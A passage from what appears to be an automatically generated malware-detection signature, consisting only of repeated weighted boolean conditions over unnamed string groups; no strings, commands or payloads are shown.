            ((1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_2_*))) or
            ((2 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_6_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_3_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*))) or
            ((1 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 4 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 1 of ($x_6_*) and 4 of ($x_5_*) and 4 of ($x_4_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 2 of ($x_6_*) and 4 of ($x_5_*) and 2 of ($x_4_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_4_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_4_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 2 of ($x_5_*) and 3 of ($x_4_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 3 of ($x_5_*) and 2 of ($x_4_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_2_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_3_*))) or
            ((1 of ($x_10_*) and 3 of ($x_6_*) and 4 of ($x_5_*) and 1 of ($x_4_*))) or
            ((2 of ($x_10_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 1 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 4 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 2 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 3 of ($x_4_*) and 3 of ($x_3_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 2 of ($x_3_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 4 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_10_*) and 3 of ($x_5_*) and 1 of ($x_4_*) and 3 of ($x_3_*) and 1 of ($x_2_*))) or
